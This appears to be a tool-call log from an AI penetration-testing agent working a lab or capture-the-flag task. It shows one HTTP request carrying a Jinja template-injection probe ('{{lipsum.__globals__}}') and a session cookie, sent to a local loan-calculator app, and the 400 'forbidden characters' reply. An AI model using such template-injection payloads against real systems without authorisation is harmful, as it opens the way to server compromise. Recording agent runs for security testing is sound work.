# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-2
- **Identifier**: probe_lipsum_globals
- **Call ID**: 3JD0f0N5boRaU23wYx2MPRcaRAA

## Parameters

Parameter generation took **5.31s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "tool": "do_http_request",
  "identifier": "probe_lipsum_globals",
  "params": {
    "headers": "Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS4_g.D0GXmU7_m1n1jWuLbsYvzbRqCT8",
    "https": "auto",
    "method": "GET",
    "query-params": "principal={{lipsum.__globals__}}&payment=212.47&term=60",
    "redirect-times": 0,
    "show-request": "no",
    "timeout": 10,
    "url": "http://127.0.0.1:32848/total_loan_payments"
  },
  "call_expectations": "~2s, expect 400 forbidden characters confirming lipsum keyword also blocked by curly brace filter"
}
```
``````````

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS4_g.D0GXmU7_m1n1jWuLbsYvzbRqCT8'
https: auto
method: GET
query-params: principal={{lipsum.__globals__}}&payment=212.47&term=60
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32848/total_loan_payments
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32848/total_loan_payments)
[info] request packet (324 bytes):
GET /total_loan_payments?principal=%7B%7Blipsum.__globals__%7D%7D&payment=212.47&term=60 HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS4_g.D0GXmU7_m1n1jWuLbsYvzbRqCT8


[info] remote 127.0.0.1:32848 is open
[info] dns: 325ns, connect: 270.668µs, server: 2.492595ms, total: 3.312636ms
[info] response: HTTP/1.1 400 BAD REQUEST (body size: 56)
[info] response packet [size:310] saved to /home/djx/yakit-projects/temp/http-response-917264283.txt
[info] response packet (310 bytes):
HTTP/1.1 400 BAD REQUEST
Date: Fri, 04 Dec 2026 02:33:59 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 56

GET parameter `principal` contains forbidden characters.
``````````

## STDERR

(empty)
